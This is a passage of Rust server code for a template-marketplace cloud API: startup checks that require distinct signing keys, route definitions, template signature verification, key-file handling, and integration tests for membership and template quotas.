        if !self.official_template_signing_key_from_env {
            return Err(
                "生产模式拒绝启动: 缺少 WPMMCC_OFFICIAL_TEMPLATE_SIGNING_PKCS8_B64 或 WPMMCC_OFFICIAL_TEMPLATE_SIGNING_KEY_PATH（官方模板包须使用独立签名密钥）"
                    .to_string(),
            );
        }
        if !self.registry_signing_key_from_env {
            return Err(
                "生产模式拒绝启动: 缺少 WPMMCC_REGISTRY_SIGNING_PKCS8_B64 或 WPMMCC_REGISTRY_SIGNING_KEY_PATH（Track-B 注册表签名密钥）"
                    .to_string(),
            );
        }
        let relay_pub = self.relay_public_key_b64();
        let template_pub = self.template_public_key_b64();
        let official_pub = self.official_template_public_key_b64();
        let registry_pub = self.registry_public_key_b64();
        let pubs = [
            ("社区模板", template_pub.as_str()),
            ("官方模板", official_pub.as_str()),
            ("relay 票据", relay_pub.as_str()),
            ("Track-B 注册表", registry_pub.as_str()),
        ];
        for i in 0..pubs.len() {
            for j in (i + 1)..pubs.len() {
                if pubs[i].1 == pubs[j].1 {
                    return Err(format!(
                        "生产模式拒绝启动: {} 与 {} Ed25519 公钥相同，禁止共用同一把密钥（官方/社区/relay/Track-B 须两两不同；官方密钥不覆盖 REG-01 自定义注册表资产）",
                        pubs[i].0, pubs[j].0
                    ));
                }
            }
        }

        Ok(())
    }

    /// Test/helper: mark TEMPLATE + official TEMPLATE + Track-B keys as env-configured.
    pub fn with_signing_keys_marked_from_env(mut self) -> Self {
        self.template_signing_key_from_env = true;
        self.official_template_signing_key_from_env = true;
        self.registry_signing_key_from_env = true;
        self
    }
}

pub fn is_loopback_listen_addr(listen_addr: &str) -> bool {
    let addr = listen_addr.trim().to_ascii_lowercase();
    addr.starts_with("127.0.0.1:")
        || addr.starts_with("localhost:")
        || addr.starts_with("[::1]:")
}

pub fn build_router(state: CloudState) -> Router {
    let sec_state = SecurityMiddlewareState {
        limiter: Arc::new(SharedRateLimiter::from_state(&state)),
        metrics: state.metrics.clone(),
        trust_proxy_headers: state.trust_proxy_headers,
    };
    let cors_layer = build_cors_layer(&state.cors_origins);
    let binary_upload = middleware::from_fn_with_state(
        templates::TemplateUploadEncoding::Binary,
        templates::check_template_upload_request,
    );
    let json_upload = middleware::from_fn_with_state(
        templates::TemplateUploadEncoding::Json,
        templates::check_template_upload_request,
    );
    let version_upload = middleware::from_fn_with_state(
        templates::TemplateUploadEncoding::ByContentType,
        templates::check_template_upload_request,
    );
    // Outer layer: auth+quota/paid+publish-upload rate-limit before size-bound body buffering
    // (H05 / PUB-02 pre-body; RATE_LIMITED shares the unpaid/quota early-reject path).
    let community_publish_pre_body = middleware::from_fn_with_state(
        state.clone(),
        templates::check_community_publish_pre_body,
    );
    let community_version_pre_body = middleware::from_fn_with_state(
        state.clone(),
        templates::check_community_version_pre_body,
    );
    // PUB-02-ADMIN: auth (+ size via upload layer) before body buffer; community quota
    // intentionally skipped for official/admin publish (documented in openapi + AGENTS.md).
    let admin_upload_pre_body = middleware::from_fn_with_state(
        state.clone(),
        templates::check_admin_upload_pre_body,
    );
    let template_uploads = Router::new()
        .route(
            "/v1/templates",
            get(templates::list_templates).merge(
                post(templates::publish_template)
                    .layer(json_upload.clone())
                    .layer(community_publish_pre_body.clone()),
            ),
        )
        .route(
            "/v1/templates/upload",
            post(templates::upload_template)
                .layer(binary_upload.clone())
                .layer(community_publish_pre_body),
        )
        .route(
            "/v1/templates/{id}/versions",
            post(templates::publish_template_version)
                .layer(version_upload.clone())
                .layer(community_version_pre_body),
        )
        .route(
            "/v1/admin/templates",
            get(admin::list_templates).merge(
                post(templates::admin_publish_official_template)
                    .layer(json_upload)
                    .layer(admin_upload_pre_body.clone()),
            ),
        )
        .route(
            "/v1/admin/templates/upload",
            post(templates::admin_upload_official_template)
                .layer(binary_upload)
                .layer(admin_upload_pre_body.clone()),
        )
        .route(
            "/v1/admin/templates/{id}/versions",
            post(templates::admin_publish_official_version)
                .layer(version_upload)
                .layer(admin_upload_pre_body),
        )
        .layer(DefaultBodyLimit::disable()); // The upload middleware bounds the stream instead.

    Router::new()
        .route("/health", get(health))
        .route("/metrics", get(prometheus_metrics))
        .route("/v1/meta/relay-public-key", get(relay_public_key))
        .route("/v1/meta/template-public-key", get(template_public_key))
        .route(
            "/v1/meta/registry-public-key",
            get(registry_dist::registry_public_key),
        )
        .route(
            "/v1/meta/registry/bundle",
            get(registry_dist::registry_bundle),
        )
        .route(
            "/v1/meta/registry/{asset}",
            get(registry_dist::registry_single_asset),
        )
        // Auth Lifecycle, GDPR/PIPL Account Controls & Quotas
        .route("/v1/auth/register", post(auth::register))
        .route("/v1/auth/login", post(auth::login))
        .route("/v1/auth/logout", post(auth::logout))
        .route("/v1/auth/desktop-code", post(auth::create_desktop_code))
        .route(
            "/v1/auth/desktop-exchange",
            post(auth::exchange_desktop_code),
        )
        .route(
            "/v1/auth/request-email-verify",
            post(auth::request_email_verify),
        )
        .route("/v1/auth/verify-email", post(auth::verify_email))
        .route(
            "/v1/auth/password-reset/request",
            post(auth::password_reset_request),
        )
        .route(
            "/v1/auth/password-reset/confirm",
            post(auth::password_reset_confirm),
        )
        .route("/v1/auth/sessions", get(auth::list_sessions))
        .route("/v1/auth/sessions/current", delete(auth::logout))
        .route(
            "/v1/auth/sessions/{device_id}",
            delete(auth::revoke_session),
        )
        .route("/v1/me", get(auth::me))
        .route("/v1/account/export", get(auth::export_account))
        .route("/v1/account/delete", post(auth::delete_account))
        .route("/v1/account", delete(auth::delete_account))
        // Commercial Billing, Receipts & Relay Metering
        .route("/v1/billing/checkout", post(billing::checkout))
        .route("/v1/billing/orders", get(billing::list_orders))
        .route(
            "/v1/billing/orders/{id}/receipt",
            get(billing::get_order_receipt),
        )
        .route("/v1/billing/webhook", post(billing::billing_webhook))
        .route(
            "/v1/billing/webhook/{provider}",
            post(payment_providers::provider_webhook),
        )
        .route("/v1/internal/relay/usage", post(billing::ingest_relay_usage))
        .route(
            "/v1/internal/relay/reservations/claim",
            post(collab::claim_relay_reservation),
        )
        // Template Marketplace, Security Scan, Binary Upload & 10,000+ ACL
        .merge(template_uploads)
        .route("/v1/templates/redeem", post(templates::redeem_invite_code))
        .route("/v1/templates/{id}/grants/csv", post(templates::grant_csv))
        .route(
            "/v1/templates/{id}/grants/revoke",
            post(templates::revoke_template_grant),
        )
        .route(
            "/v1/templates/{id}/invite-codes",
            post(templates::create_invite_code),
        )
        .route(
            "/v1/templates/{id}/invite-codes/deactivate",
            post(templates::deactivate_invite_code),
        )
        .route(
            "/v1/templates/{id}/grants/webhook",
            post(templates::grant_webhook),
        )
        .route(
            "/v1/templates/{id}/delist",
            post(templates::delist_template),
        )
        .route(
            "/v1/templates/{id}/relist",
            post(templates::relist_template),
        )
        .route("/v1/templates/{id}/acquire", post(templates::acquire_template))
        .route(
            "/v1/cdn/templates/{id}/{version}",
            get(templates::cdn_download),
        )
        // Admin RBAC/TOTP Console, Multi-Admin Auth & Ops Controls
        .route("/v1/admin/auth/login", post(admin::admin_login))
        .route("/v1/admin/auth/me", get(admin::admin_me))
        .route("/v1/admin/auth/logout", post(admin::admin_logout))
        .route(
            "/v1/admin/admin-users",
            get(admin::list_admin_users).post(admin::create_admin_user),
        )
        .route(
            "/v1/admin/admin-users/{id}/status",
            post(admin::update_admin_user_status),
        )
        .route(
            "/v1/admin/billing/wechat-certs",
            get(payment_providers::admin_list_wechat_certs),
        )
        .route(
            "/v1/admin/billing/wechat-certs/reload",
            post(payment_providers::admin_reload_wechat_certs),
        )
        .route("/v1/admin/email-outbox", get(auth::admin_list_email_outbox))
        .route(
            "/v1/admin/email-outbox/drain",
            post(auth::admin_drain_email_outbox),
        )
        .route(
            "/v1/admin/storage/orphan-cleanup",
            post(templates::admin_orphan_storage_cleanup),
        )
        .route(
            "/v1/admin/templates/{id}/suspend",
            post(templates::admin_suspend_template),
        )
        .route(
            "/v1/admin/templates/{id}/unsuspend",
            post(admin::unsuspend_template),
        )
        .route(
            "/v1/admin/templates/{id}/versions/{version}/promote",
            post(templates::admin_promote_template_version),
        )
        .route("/v1/admin/overview", get(admin::overview))
        .route(
            "/v1/admin/templates/{id}/review",
            post(admin::review_template),
        )
        .route("/v1/admin/users", get(admin::list_users))
        .route(
            "/v1/admin/users/{id}/status",
            post(admin::update_user_status),
        )
        .route(
            "/v1/admin/users/{id}/membership-grant",
            post(admin::grant_membership),
        )
        .route("/v1/admin/orders", get(admin::list_orders))
        .route("/v1/admin/orders/{id}/refund", post(admin::refund_order))
        .route("/v1/admin/audit-logs", get(admin::list_audit_logs))
        .route(
            "/v1/admin/registry/reload",
            post(registry_dist::admin_reload_registry),
        )
        // Organizations ($0 container; seat-gated), invites, skills, env, staging, p2p expose
        .route(
            "/v1/organizations",
            get(orgs::list_organizations).post(orgs::create_organization),
        )
        .route(
            "/v1/organizations/invitations",
            get(orgs::list_my_org_invitations),
        )
        .route(
            "/v1/organizations/invitations/accept",
            post(orgs::accept_org_invitation),
        )
        .route(
            "/v1/organizations/invitations/{invitation_id}/decline",
            post(orgs::decline_org_invitation),
        )
        .route(
            "/v1/organizations/{id}/members",
            get(orgs::list_org_members),
        )
        .route(
            "/v1/organizations/{id}/invitations",
            post(orgs::create_org_invitation),
        )
        .route(
            "/v1/organizations/{id}/leave",
            post(orgs::leave_organization),
        )
        .route(
            "/v1/organizations/{id}/skills",
            get(orgs::list_org_skills).post(orgs::publish_org_skill),
        )
        .route(
            "/v1/organizations/{id}/skills/{skill_id}/download",
            get(orgs::download_org_skill),
        )
        .route(
            "/v1/organizations/{id}/env-bindings",
            get(orgs::list_env_bindings).post(orgs::create_env_binding),
        )
        .route(
            "/v1/organizations/{id}/remote-targets",
            get(orgs::list_remote_targets).post(orgs::create_remote_target),
        )
        .route(
            "/v1/organizations/{id}/p2p-expose",
            post(orgs::create_p2p_expose_ticket),
        )
        .route(
            "/v1/organizations/{id}/p2p-expose/{ticket_id}",
            delete(orgs::revoke_p2p_expose_ticket),
        )
        // Shared Projects (org-scoped preferred), Invitations, Leave, Transfer, Rendezvous & Relay Tickets
        .route(
            "/v1/shared-projects",
            get(collab::list_shared_projects).post(collab::create_shared_project),
        )
        .route(
            "/v1/shared-projects/invitations",
            get(collab::list_my_invitations),
        )
        .route(
            "/v1/shared-projects/invitations/accept",
            post(collab::accept_invitation),
        )
        .route(
            "/v1/shared-projects/invitations/{invitation_id}/accept",
            post(collab::accept_invitation_by_id),
        )
        .route(
            "/v1/shared-projects/invitations/{invitation_id}/decline",
            post(collab::decline_invitation),
        )
        .route(
            "/v1/shared-projects/{id}/invitations",
            get(collab::list_project_invitations).post(collab::create_invitation),
        )
        .route(
            "/v1/shared-projects/{id}/invitations/{invitation_id}",
            delete(collab::revoke_invitation),
        )
        .route(
            "/v1/shared-projects/{id}/leave",
            post(collab::leave_shared_project),
        )
        .route(
            "/v1/shared-projects/{id}/transfer-ownership",
            post(collab::transfer_ownership),
        )
        .route(
            "/v1/shared-projects/{id}/members",
            get(collab::list_members).post(collab::add_member),
        )
        .route(
            "/v1/shared-projects/{id}/members/{user_id}",
            delete(collab::remove_member),
        )
        .route(
            "/v1/shared-projects/{id}/rendezvous",
            post(collab::rendezvous),
        )
        .route(
            "/v1/shared-projects/{id}/relay-ticket",
            post(collab::issue_relay_ticket),
        )
        .layer(middleware::from_fn_with_state(
            sec_state,
            rate_limit_middleware,
        ))
        .layer(cors_layer)
        .with_state(state)
}

async fn health(
    axum::extract::State(state): axum::extract::State<CloudState>,
) -> impl IntoResponse {
    let storage_backend = if state.pg_store.is_some() {
        "postgres"
    } else {
        "sqlite"
    };
    let object_store = match state.object_store {
        TemplateObjectStore::S3Compatible { .. } => "s3",
        TemplateObjectStore::LocalDisk { .. } => "local",
    };
    Json(serde_json::json!({
        "ok": true,
        "service": "wpmmcc-cloud-api",
        "free_tier_requires_login": false,
        "storage_backend": storage_backend,
        "object_store": object_store
    }))
}

async fn relay_public_key(
    axum::extract::State(state): axum::extract::State<CloudState>,
) -> impl IntoResponse {
    Json(serde_json::json!({
        "ok": true,
        "public_key_b64": state.relay_public_key_b64()
    }))
}

async fn template_public_key(
    axum::extract::State(state): axum::extract::State<CloudState>,
    Query(query): Query<BTreeMap<String, String>>,
) -> impl IntoResponse {
    let community = state.template_public_key_b64();
    let official = state.official_template_public_key_b64();
    // Compat: `public_key_b64` stays community unless `?kind=official`.
    let public_key_b64 = match query.get("kind").map(|s| s.as_str()) {
        Some("official") => official.clone(),
        _ => community.clone(),
    };
    Json(serde_json::json!({
        "ok": true,
        "algorithm": "ed25519",
        "public_key_b64": public_key_b64,
        "community_public_key_b64": community,
        "official_public_key_b64": official,
    }))
}

/// compat: since 2026-12, remove from post-H05 when v1 envelopes are retired
pub fn cloud_tpl_canonical_message_v1(
    tpl_id: &str,
    version: &str,
    package_sha256: &str,
) -> String {
    format!(
        "wpmmcc-cloud-tpl-v1\n{tpl_id}\n{version}\n{}",
        package_sha256.to_ascii_lowercase()
    )
}

/// H05 / PUB-05 signature envelope v2: covers `is_official` in the signed bytes.
pub fn cloud_tpl_canonical_message_v2(
    tpl_id: &str,
    version: &str,
    package_sha256: &str,
    is_official: bool,
) -> String {
    let official = if is_official { "true" } else { "false" };
    format!(
        "wpmmcc-cloud-tpl-v2\n{tpl_id}\n{version}\n{}\n{official}",
        package_sha256.to_ascii_lowercase()
    )
}

/// H05 / PUB-05 envelope v2.1: extends v2 with `owner_id` + `visibility` (compat bump;
/// mutating either field without resign must fail-closed).
///
/// Canonical:
/// `wpmmcc-cloud-tpl-v2.1\n{id}\n{ver}\n{sha}\n{true|false}\n{owner_id}\n{visibility}`
pub fn cloud_tpl_canonical_message_v2_1(
    tpl_id: &str,
    version: &str,
    package_sha256: &str,
    is_official: bool,
    owner_id: &str,
    visibility: &str,
) -> String {
    let official = if is_official { "true" } else { "false" };
    format!(
        "wpmmcc-cloud-tpl-v2.1\n{tpl_id}\n{version}\n{}\n{official}\n{owner_id}\n{visibility}",
        package_sha256.to_ascii_lowercase()
    )
}

/// Verify a cloud template package signature under the extended (v2.1) envelope.
/// Requires `owner_id` + `visibility` claims; returns `Ok(signed_is_official)` on match.
/// Falls back to legacy v1 for install-only (never grants official trust). Does **not**
/// accept plain v2 when verifying a v2.1 claim path (fail-closed on envelope mismatch).
#[allow(clippy::too_many_arguments, clippy::result_unit_err)]
pub fn verify_cloud_tpl_package_signature_v2_1(
    trusted_pub_b64: &str,
    tpl_id: &str,
    version: &str,
    package_sha256: &str,
    signature_b64: &str,
    claimed_is_official: bool,
    claimed_owner_id: &str,
    claimed_visibility: &str,
) -> Result<bool, ()> {
    let Ok(pub_bytes) = B64.decode(trusted_pub_b64.trim().as_bytes()) else {
        return Err(());
    };
    let Ok(sig_bytes) = B64.decode(signature_b64.trim().as_bytes()) else {
        return Err(());
    };
    let pk = ring::signature::UnparsedPublicKey::new(&ring::signature::ED25519, &pub_bytes);

    let v21 = cloud_tpl_canonical_message_v2_1(
        tpl_id,
        version,
        package_sha256,
        claimed_is_official,
        claimed_owner_id,
        claimed_visibility,
    );
    if pk.verify(v21.as_bytes(), &sig_bytes).is_ok() {
        return Ok(claimed_is_official);
    }
    // compat: accept unsigned-official v1 envelopes for install only
    let v1 = cloud_tpl_canonical_message_v1(tpl_id, version, package_sha256);
    if pk.verify(v1.as_bytes(), &sig_bytes).is_ok() {
        return Ok(false);
    }
    Err(())
}

pub fn sign_hmac_b64(secret: &str, data: &[u8]) -> String {
    let key = hmac::Key::new(hmac::HMAC_SHA256, secret.as_bytes());
    B64.encode(hmac::sign(&key, data).as_ref())
}

pub fn verify_hmac_b64(secret: &str, data: &[u8], sig_b64: &str) -> bool {
    if secret.trim().is_empty() {
        return false;
    }
    let Ok(sig) = B64.decode(sig_b64.trim().as_bytes()) else {
        return false;
    };
    let key = hmac::Key::new(hmac::HMAC_SHA256, secret.as_bytes());
    hmac::verify(&key, data, &sig).is_ok()
}

fn load_or_create_relay_signing_key(storage_dir: &Path) -> Result<Ed25519KeyPair, CloudError> {
    let key_path = storage_dir.join("cloud-relay-ed25519.pkcs8");
    if key_path.is_file()
        && let Ok(bytes) = fs::read(&key_path)
        && let Ok(kp) = Ed25519KeyPair::from_pkcs8(&bytes)
    {
        return Ok(kp);
    }

    let doc = Ed25519KeyPair::generate_pkcs8(&SystemRandom::new())
        .map_err(|_| CloudError::Internal("生成云端 Ed25519 票据私钥失败".to_string()))?;
    let kp = Ed25519KeyPair::from_pkcs8(doc.as_ref())
        .map_err(|_| CloudError::Internal("解析云端 Ed25519 票据私钥失败".to_string()))?;
    write_pkcs8_key_file_0600(&key_path, doc.as_ref())?;
    Ok(kp)
}

/// H05 / PUB-06: template package signing key, separate from relay tickets and Track-B.
/// Prefer `WPMMCC_TEMPLATE_SIGNING_PKCS8_B64` / `WPMMCC_TEMPLATE_SIGNING_KEY_PATH`;
/// development may auto-generate `cloud-template-ed25519.pkcs8` at mode 0600.
/// Returns `(keypair, loaded_from_env)`.
fn load_or_create_template_signing_key(
    storage_dir: &Path,
) -> Result<(Ed25519KeyPair, bool), CloudError> {
    if let Ok(b64) = std::env::var("WPMMCC_TEMPLATE_SIGNING_PKCS8_B64") {
        let trimmed = b64.trim();
        if !trimmed.is_empty() {
            let bytes = B64.decode(trimmed.as_bytes()).map_err(|_| {
                CloudError::Internal("WPMMCC_TEMPLATE_SIGNING_PKCS8_B64 不是有效 Base64".to_string())
            })?;
            let kp = Ed25519KeyPair::from_pkcs8(&bytes).map_err(|_| {
                CloudError::Internal(
                    "WPMMCC_TEMPLATE_SIGNING_PKCS8_B64 不是有效 Ed25519 PKCS#8".to_string(),
                )
            })?;
            return Ok((kp, true));
        }
    }

    if let Ok(path_str) = std::env::var("WPMMCC_TEMPLATE_SIGNING_KEY_PATH") {
        let trimmed = path_str.trim();
        if !trimmed.is_empty() {
            let bytes = fs::read(Path::new(trimmed)).map_err(|e| {
                CloudError::Internal(format!("读取模板包签名私钥 `{trimmed}` 失败: {e}"))
            })?;
            let kp = Ed25519KeyPair::from_pkcs8(&bytes).map_err(|_| {
                CloudError::Internal("模板包签名私钥文件不是有效 Ed25519 PKCS#8".to_string())
            })?;
            return Ok((kp, true));
        }
    }

    let key_path = storage_dir.join("cloud-template-ed25519.pkcs8");
    if key_path.is_file()
        && let Ok(bytes) = fs::read(&key_path)
        && let Ok(kp) = Ed25519KeyPair::from_pkcs8(&bytes)
    {
        return Ok((kp, false));
    }

    let doc = Ed25519KeyPair::generate_pkcs8(&SystemRandom::new())
        .map_err(|_| CloudError::Internal("生成模板包 Ed25519 签名私钥失败".to_string()))?;
    let kp = Ed25519KeyPair::from_pkcs8(doc.as_ref())
        .map_err(|_| CloudError::Internal("解析模板包 Ed25519 签名私钥失败".to_string()))?;
    write_pkcs8_key_file_0600(&key_path, doc.as_ref())?;
    Ok((kp, false))
}

/// H05 / PUB-05: official template package signing key, distinct from community TEMPLATE,
/// relay tickets, and Track-B REGISTRY. Prefer `WPMMCC_OFFICIAL_TEMPLATE_SIGNING_PKCS8_B64`
/// / `WPMMCC_OFFICIAL_TEMPLATE_SIGNING_KEY_PATH`; development may auto-generate
/// `cloud-official-template-ed25519.pkcs8` at mode 0600.
/// Returns `(keypair, loaded_from_env)`.
fn load_or_create_official_template_signing_key(
    storage_dir: &Path,
) -> Result<(Ed25519KeyPair, bool), CloudError> {
    if let Ok(b64) = std::env::var("WPMMCC_OFFICIAL_TEMPLATE_SIGNING_PKCS8_B64") {
        let trimmed = b64.trim();
        if !trimmed.is_empty() {
            let bytes = B64.decode(trimmed.as_bytes()).map_err(|_| {
                CloudError::Internal(
                    "WPMMCC_OFFICIAL_TEMPLATE_SIGNING_PKCS8_B64 不是有效 Base64".to_string(),
                )
            })?;
            let kp = Ed25519KeyPair::from_pkcs8(&bytes).map_err(|_| {
                CloudError::Internal(
                    "WPMMCC_OFFICIAL_TEMPLATE_SIGNING_PKCS8_B64 不是有效 Ed25519 PKCS#8"
                        .to_string(),
                )
            })?;
            return Ok((kp, true));
        }
    }

    if let Ok(path_str) = std::env::var("WPMMCC_OFFICIAL_TEMPLATE_SIGNING_KEY_PATH") {
        let trimmed = path_str.trim();
        if !trimmed.is_empty() {
            let bytes = fs::read(Path::new(trimmed)).map_err(|e| {
                CloudError::Internal(format!("读取官方模板包签名私钥 `{trimmed}` 失败: {e}"))
            })?;
            let kp = Ed25519KeyPair::from_pkcs8(&bytes).map_err(|_| {
                CloudError::Internal("官方模板包签名私钥文件不是有效 Ed25519 PKCS#8".to_string())
            })?;
            return Ok((kp, true));
        }
    }

    let key_path = storage_dir.join("cloud-official-template-ed25519.pkcs8");
    if key_path.is_file()
        && let Ok(bytes) = fs::read(&key_path)
        && let Ok(kp) = Ed25519KeyPair::from_pkcs8(&bytes)
    {
        return Ok((kp, false));
    }

    let doc = Ed25519KeyPair::generate_pkcs8(&SystemRandom::new()).map_err(|_| {
        CloudError::Internal("生成官方模板包 Ed25519 签名私钥失败".to_string())
    })?;
    let kp = Ed25519KeyPair::from_pkcs8(doc.as_ref()).map_err(|_| {
        CloudError::Internal("解析官方模板包 Ed25519 签名私钥失败".to_string())
    })?;
    write_pkcs8_key_file_0600(&key_path, doc.as_ref())?;
    Ok((kp, false))
}

fn write_pkcs8_key_file_0600(path: &Path, bytes: &[u8]) -> Result<(), CloudError> {
    #[cfg(unix)]
    {
        use std::io::Write;
        use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
        let mut file = fs::OpenOptions::new()
            .write(true)
            .create(true)
            .truncate(true)
            .mode(0o600)
            .open(path)?;
        file.write_all(bytes)?;
        file.sync_all()?;
        let _ = fs::set_permissions(path, fs::Permissions::from_mode(0o600));
    }
    #[cfg(not(unix))]
    {
        fs::write(path, bytes)?;
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::Utc;
    use rusqlite::params;
    use tokio::net::TcpListener;
    use uuid::Uuid;
    use wpmmcc_p2p_sync::{
        e2ee::{generate_project_e2ee_key, open_e2ee_payload, seal_e2ee_payload},
        identity::DeviceIdentity,
        transport::{RelayTicket, TransportPath, poll_relay_inbox, send_envelope_smart},
    };
    use wpmmcc_relay_server::{RelayState, build_router as build_relay_router};

    struct TempDir(PathBuf);
    impl TempDir {
        fn new(label: &str) -> Self {
            let p = std::env::temp_dir()
                .join(format!("wpmmcc-cloud-{label}-{}", Uuid::new_v4().simple()));
            fs::create_dir_all(&p).unwrap();
            Self(p)
        }
    }
    impl Drop for TempDir {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.0);
        }
    }

    async fn spawn_cloud(label: &str) -> (TempDir, CloudState, String, tokio::task::JoinHandle<()>) {
        let dir = TempDir::new(label);
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true);
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let s_clone = state.clone();
        let h = tokio::spawn(async move {
            let _ = axum::serve(
                listener,
                build_router(s_clone).into_make_service_with_connect_info::<std::net::SocketAddr>(),
            )
            .await;
        });
        (dir, state, format!("http://{addr}"), h)
    }

    async fn register_and_pay(
        client: &reqwest::Client,
        base: &str,
        email: &str,
        pay_membership: bool,
    ) -> (String, String) {
        let reg: serde_json::Value = client
            .post(format!("{base}/v1/auth/register"))
            .json(&serde_json::json!({ "email": email, "password": "password123" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let uid = reg["user_id"].as_str().unwrap().to_string();
        let tok = reg["access_token"].as_str().unwrap().to_string();

        if pay_membership {
            let chk: serde_json::Value = client
                .post(format!("{base}/v1/billing/checkout"))
                .bearer_auth(&tok)
                .json(&serde_json::json!({ "sku": "membership_annual_15usd" }))
                .send()
                .await
                .unwrap()
                .json()
                .await
                .unwrap();
            let ord = chk["order_id"].as_str().unwrap();
            let body = serde_json::to_vec(&serde_json::json!({ "order_id": ord })).unwrap();
            let sig = sign_hmac_b64("bill_sec", &body);
            let wh = client
                .post(format!("{base}/v1/billing/webhook"))
                .header("X-Billing-Signature", sig)
                .header("Content-Type", "application/json")
                .body(body)
                .send()
                .await
                .unwrap();
            assert!(wh.status().is_success());
        }
        (uid, tok)
    }

    async fn invite_and_accept_member(
        client: &reqwest::Client,
        base: &str,
        sp_id: &str,
        owner_tok: &str,
        invitee_email: &str,
        invitee_tok: &str,
    ) -> StatusCode {
        let inv_resp = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/invitations"))
            .bearer_auth(owner_tok)
            .json(&serde_json::json!({ "email_or_id": invitee_email }))
            .send()
            .await
            .unwrap();
        assert_eq!(inv_resp.status(), StatusCode::OK);
        let inv_json: serde_json::Value = inv_resp.json().await.unwrap();
        assert_eq!(inv_json["status"], "invitation_submitted");

        let my_invs: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/invitations"))
            .bearer_auth(invitee_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let inv_id = my_invs["invitations"]
            .as_array()
            .unwrap()
            .iter()
            .find(|i| i["shared_project_id"] == sp_id && i["status"] == "pending")
            .expect("expected pending invitation in invitee inbox")["invitation_id"]
            .as_str()
            .unwrap()
            .to_string();

        client
            .post(format!("{base}/v1/shared-projects/invitations/{inv_id}/accept"))
            .bearer_auth(invitee_tok)
            .send()
            .await
            .unwrap()
            .status()
    }

    #[tokio::test]
    async fn free_public_templates_require_zero_login_and_paid_quotas_are_enforced() {
        let (_dir, _state, base, handle) = spawn_cloud("quotas").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (author_uid, author_tok) = register_and_pay(&client, &base, "author@example.com", true).await;
        assert!(author_uid.starts_with("usr_"));

        let free_pkg_bytes = make_spec_tplpkg("web", vec![]);
        let payload_b64 = B64.encode(&free_pkg_bytes);
        let pub_resp: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&author_tok)
            .json(&serde_json::json!({
                "slug": "free-web-starter",
                "name": "Free Web Starter",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": payload_b64
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let free_tpl_id = pub_resp["template_id"].as_str().unwrap().to_string();

        // Free unauthenticated user can list and download WITHOUT Authorization header!
        let anon_list: serde_json::Value = client
            .get(format!("{base}/v1/templates"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(anon_list["templates"].as_array().unwrap().len(), 1);

        let acq: serde_json::Value = client
            .post(format!("{base}/v1/templates/{free_tpl_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let cdn_url = format!("{base}{}", acq["download_url"].as_str().unwrap());
        let downloaded = client.get(cdn_url).send().await.unwrap().bytes().await.unwrap();
        assert_eq!(downloaded.as_ref(), free_pkg_bytes.as_slice());

        // Enforce 100-template cap per paid member (99 more ok -> 101st MUST fail 403)
        for idx in 2..=100 {
            let r = client
                .post(format!("{base}/v1/templates"))
                .bearer_auth(&author_tok)
                .json(&serde_json::json!({
                    "slug": format!("tpl-{idx}"),
                    "name": format!("Template {idx}"),
                    "profile": "web",
                    "visibility": "free_public",
                    "version": "1.0.0",
                    "tplpkg_b64": payload_b64
                }))
                .send()
                .await
                .unwrap();
            assert!(r.status().is_success(), "template #{idx} should succeed");
        }
        let tpl_101 = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&author_tok)
            .json(&serde_json::json!({
                "slug": "tpl-101",
                "name": "Template 101",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": payload_b64
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(tpl_101.status(), StatusCode::FORBIDDEN);

        // Enforce 5-member cap per shared project (owner + 4 members ok -> 6th member MUST fail 403)
        let sp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects"))
            .bearer_auth(&author_tok)
            .json(&serde_json::json!({ "name": "Team Workspace" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp["shared_project_id"].as_str().unwrap();

        let mut m_toks = Vec::new();
        for i in 1..=4 {
            let email = format!("m{i}@example.com");
            let (_uid, tok) = register_and_pay(&client, &base, &email, true).await;
            let status =
                invite_and_accept_member(&client, &base, sp_id, &author_tok, &email, &tok).await;
            assert_eq!(status, StatusCode::OK);
            m_toks.push(tok);
        }
        let (_m5_uid, m5_tok) = register_and_pay(&client, &base, "m5@example.com", true).await;
        // K29: Direct POST /members is permanently retired with 410 Gone
        let direct_deprecated = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/members"))
            .bearer_auth(&author_tok)
            .json(&serde_json::json!({ "email_or_id": "m5@example.com" }))
            .send()
            .await
            .unwrap();
        assert_eq!(direct_deprecated.status(), StatusCode::GONE);
        // Inviting a 6th member when the owner's project is already at 5/5 cap MUST return 403 ForbiddenQuota
        let sixth_inv = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/invitations"))
            .bearer_auth(&author_tok)
            .json(&serde_json::json!({ "email_or_id": "m5@example.com" }))
            .send()
            .await
            .unwrap();
        assert_eq!(sixth_inv.status(), StatusCode::FORBIDDEN);
        let m5_inbox: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/invitations"))
            .bearer_auth(&m5_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert!(
            m5_inbox["invitations"].as_array().unwrap().is_empty(),
            "6th member must NOT receive invitation when project is already at 5-member cap"
        );

        handle.abort();
    }

